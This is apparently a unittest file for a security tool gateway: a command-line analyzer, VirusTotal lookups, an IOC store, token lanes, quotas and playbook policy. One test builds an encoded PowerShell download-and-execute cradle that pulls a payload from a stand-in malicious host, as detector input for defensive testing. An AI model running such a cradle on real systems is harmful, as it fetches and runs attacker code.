import base64
import unittest
from unittest.mock import AsyncMock, MagicMock, patch

from fastapi.testclient import TestClient

import app as gw
from cmd_analyzer import analyze_commandline


class ToolGatewayTests(unittest.TestCase):
    def setUp(self):
        self.client = TestClient(gw.app)
        gw.CASE_CALL_COUNTS.clear()
        gw.AUDIT_LOG.clear()
        gw.VT_CACHE.clear()

    def test_cmd_analyzer_decodes_utf16le_base64_and_extracts_iocs(self):
        script = "IEX (New-Object Net.WebClient).DownloadString('https://evil.invalid/payload.ps1')"
        encoded = base64.b64encode(script.encode("utf-16le")).decode("ascii")
        result = analyze_commandline(
            command_line=f"powershell.exe -NoP -W Hidden -Enc {encoded}",
            process_name=r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
            parent_process=r"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE",
        )
        self.assertEqual(result["severity"], "HIGH")
        self.assertGreaterEqual(result["risk_score"], 80)
        self.assertEqual(result["commands_executed"], [])
        self.assertIn("IEX", result["decoded_strings"][0]["decoded"])
        self.assertIn("https://evil.invalid/payload.ps1", result["extracted_iocs"]["urls"])
        self.assertIn("evil.invalid", result["extracted_iocs"]["domains"])
        self.assertIn("powershell.exe", result["lolbins"])

    def test_tool_catalog_contains_only_read_tools(self):
        res = self.client.get("/tools")
        self.assertEqual(res.status_code, 200)
        tools = res.json()["tools"]
        self.assertTrue(all(t["lane"] in {"read", "intel_write"} for t in tools))
        names = {t["name"] for t in tools}
        self.assertIn("cmd.analyze_commandline", names)
        self.assertIn("siem.get_process_tree", names)
        self.assertIn("siem.get_process_prevalence", names)
        self.assertNotIn("writeback.splunk.tune", names)

    def test_unknown_tool_is_rejected_with_403(self):
        res = self.client.post("/tools/siem.run_raw_spl/invoke", json={"case_id": "C-1", "arguments": {}})
        self.assertEqual(res.status_code, 403)

    def test_dual_lane_auth_and_quota(self):
        with patch.object(gw, "TOOL_GATEWAY_READ_TOKEN", "read-secret"), \
             patch.object(gw, "TOOL_GATEWAY_WRITE_TOKEN", "write-secret"), \
             patch.object(gw, "MAX_TOOL_CALLS_PER_CASE", 2):
            self.assertEqual(self.client.get("/tools").status_code, 401)
            self.assertEqual(self.client.get("/tools", headers={"Authorization": "Bearer write-secret"}).status_code, 401)
            self.assertEqual(self.client.get("/tools", headers={"Authorization": "Bearer read-secret"}).status_code, 200)

            # Read token cannot invoke writeback
            wb = self.client.post(
                "/writeback/splunk/tune",
                headers={"Authorization": "Bearer read-secret"},
                json={"rule_name": "R", "decision": "approved_all"},
            )
            self.assertEqual(wb.status_code, 401)

            # Per-case quota
            h = {"Authorization": "Bearer read-secret"}
            r1 = self.client.post("/tools/cmd.analyze_commandline/invoke", headers=h, json={"case_id": "C-Q", "arguments": {"command_line": "whoami"}})
            r2 = self.client.post("/tools/cmd.analyze_commandline/invoke", headers=h, json={"case_id": "C-Q", "arguments": {"command_line": "whoami"}})
            r3 = self.client.post("/tools/cmd.analyze_commandline/invoke", headers=h, json={"case_id": "C-Q", "arguments": {"command_line": "whoami"}})
            self.assertEqual(r1.status_code, 200)
            self.assertEqual(r2.status_code, 200)
            self.assertEqual(r3.status_code, 429)

    def test_gateway_console_and_overview(self):
        html = self.client.get("/")
        self.assertEqual(html.status_code, 200)
        self.assertIn("Tool Vault Gateway", html.text)
        self.assertIn('id="tab-siem"', html.text)
        self.assertIn('id="tab-phish"', html.text)
        self.assertIn('id="tab-cmd"', html.text)
        self.assertIn('id="tab-vt"', html.text)
        self.assertIn('id="tab-ioc"', html.text)
        self.assertIn('id="iocAuditBody"', html.text)
        ov = self.client.get("/api/overview")
        self.assertEqual(ov.status_code, 200)
        self.assertEqual(len(ov.json()["tools"]), 10)

    def test_playbook_policy_enforcement(self):
        with patch.object(gw, "ENFORCE_PLAYBOOK_POLICY", True):
            missing = self.client.post("/tools/cmd.analyze_commandline/invoke", json={"case_id": "C-1", "arguments": {"command_line": "whoami"}})
            self.assertEqual(missing.status_code, 403)
            self.assertEqual(gw.AUDIT_LOG[0]["status"], "denied_policy")

            cross_pb2 = self.client.post("/tools/phish.analyze_payload/invoke", json={"case_id": "C-2", "playbook_id": "PB-002", "arguments": {}})
            self.assertEqual(cross_pb2.status_code, 403)
            self.assertEqual(gw.AUDIT_LOG[0]["status"], "denied_policy")

            cross_pb1 = self.client.post("/tools/cmd.analyze_commandline/invoke", json={"case_id": "C-3", "playbook_id": "PB-001", "arguments": {"command_line": "whoami"}})
            self.assertEqual(cross_pb1.status_code, 403)

            allowed_pb2 = self.client.post("/tools/cmd.analyze_commandline/invoke", json={"case_id": "C-4", "playbook_id": "PB-002", "arguments": {"command_line": "whoami"}})
            self.assertEqual(allowed_pb2.status_code, 200)

            operator = self.client.post("/tools/cmd.analyze_commandline/invoke", json={"case_id": "gateway-ui", "playbook_id": "OPERATOR", "arguments": {"command_line": "whoami"}})
            self.assertEqual(operator.status_code, 200)

    def test_vt_lookup_skips_non_routable_and_caches_result(self):
        fake_resp = MagicMock()
        fake_resp.status_code = 200
        fake_resp.raise_for_status = MagicMock()
        fake_resp.json.return_value = {
            "data": {
                "attributes": {
                    "last_analysis_stats": {"malicious": 0, "suspicious": 0, "harmless": 70, "undetected": 20},
                    "reputation": 100,
                    "as_owner": "GOOGLE",
                    "country": "US",
                }
            }
        }
        with patch.object(gw, "VT_API_KEY", "test-vt-key"), \
             patch("httpx.AsyncClient.get", new_callable=AsyncMock, return_value=fake_resp) as mock_get:
            r_priv = self.client.post("/tools/vt.lookup_ioc/invoke", json={"case_id": "C-VT", "playbook_id": "PB-002", "arguments": {"ioc": "127.0.0.1"}})
            r_inv = self.client.post("/tools/vt.lookup_ioc/invoke", json={"case_id": "C-VT", "playbook_id": "PB-002", "arguments": {"ioc": "bad.invalid"}})
            self.assertEqual(r_priv.status_code, 200)
            self.assertEqual(r_priv.json()["status"], "skipped_non_routable")
            self.assertEqual(r_inv.status_code, 200)
            self.assertEqual(r_inv.json()["status"], "skipped_non_routable")
            mock_get.assert_not_awaited()

            r_first = self.client.post("/tools/vt.lookup_ioc/invoke", json={"case_id": "C-VT", "playbook_id": "PB-002", "arguments": {"ioc": "8.8.8.8"}})
            r_second = self.client.post("/tools/vt.lookup_ioc/invoke", json={"case_id": "C-VT", "playbook_id": "PB-002", "arguments": {"ioc": "8.8.8.8"}})
            self.assertEqual(r_first.status_code, 200)
            self.assertEqual(r_first.json()["result"]["verdict"], "CLEAN")
            self.assertFalse(r_first.json()["result"]["cached"])
            self.assertEqual(r_second.status_code, 200)
            self.assertEqual(r_second.json()["result"]["verdict"], "CLEAN")
            self.assertTrue(r_second.json()["result"]["cached"])
            mock_get.assert_awaited_once()

    def test_custom_ioc_store_lookup_expiry_and_rest_api(self):
        import sqlite3
        from pathlib import Path
        from tempfile import TemporaryDirectory

        with TemporaryDirectory() as tmpdir, \
             patch.object(gw, "IOC_DB_PATH", Path(tmpdir) / "iocs.db"):
            # AI stores suspicious email via PB-001
            st = self.client.post("/tools/ioc.store/invoke", json={
                "case_id": "CASE-1", "playbook_id": "PB-001",
                "arguments": {"ioc": "phish@bad.invalid", "verdict": "SUSPICIOUS", "description": "Credential lure", "ttl_days": 30},
            })
            self.assertEqual(st.status_code, 200)
            self.assertEqual(st.json()["result"]["action"], "created")
            self.assertEqual(st.json()["result"]["ioc_type"], "email")

            # Lookup hits and increments hit_count
            lk = self.client.post("/tools/ioc.lookup/invoke", json={
                "case_id": "CASE-2", "playbook_id": "PB-001",
                "arguments": {"ioc": "phish@bad.invalid"},
            })
            self.assertTrue(lk.json()["result"]["found"])
            self.assertEqual(lk.json()["result"]["record"]["hit_count"], 1)

            # Private IP is skipped
            priv = self.client.post("/tools/ioc.store/invoke", json={
                "case_id": "CASE-1", "playbook_id": "PB-002",
                "arguments": {"ioc": "127.0.0.1", "description": "Loopback test"},
            })
            self.assertEqual(priv.json()["result"]["status"], "skipped_private_ip")

            # Expired IOC returns found=False, expired_match=True
            conn = sqlite3.connect(str(Path(tmpdir) / "iocs.db"))
            conn.execute("UPDATE custom_iocs SET expires_at='2020-01-01T00:00:00+00:00' WHERE ioc='phish@bad.invalid'")
            conn.commit()
            conn.close()
            exp = self.client.post("/tools/ioc.lookup/invoke", json={
                "case_id": "CASE-3", "playbook_id": "PB-001",
                "arguments": {"ioc": "phish@bad.invalid"},
            })
            self.assertFalse(exp.json()["result"]["found"])
            self.assertTrue(exp.json()["result"]["expired_match"])

            # Analyst REST API create -> list -> delete
            created = self.client.post("/api/iocs", json={
                "ioc": "drop.invalid", "verdict": "MALICIOUS", "description": "C2 staging domain", "ttl_days": 60,
            })
            self.assertEqual(created.status_code, 200)
            ioc_id = created.json()["record"]["id"]
            listed = self.client.get("/api/iocs").json()
            self.assertEqual(listed["total"], 1)
            self.assertEqual(listed["stats"]["expired"], 1)
            deleted = self.client.delete(f"/api/iocs/{ioc_id}")
            self.assertEqual(deleted.status_code, 200)
            self.assertEqual(self.client.get("/api/iocs").json()["total"], 0)


if __name__ == "__main__":
    unittest.main()
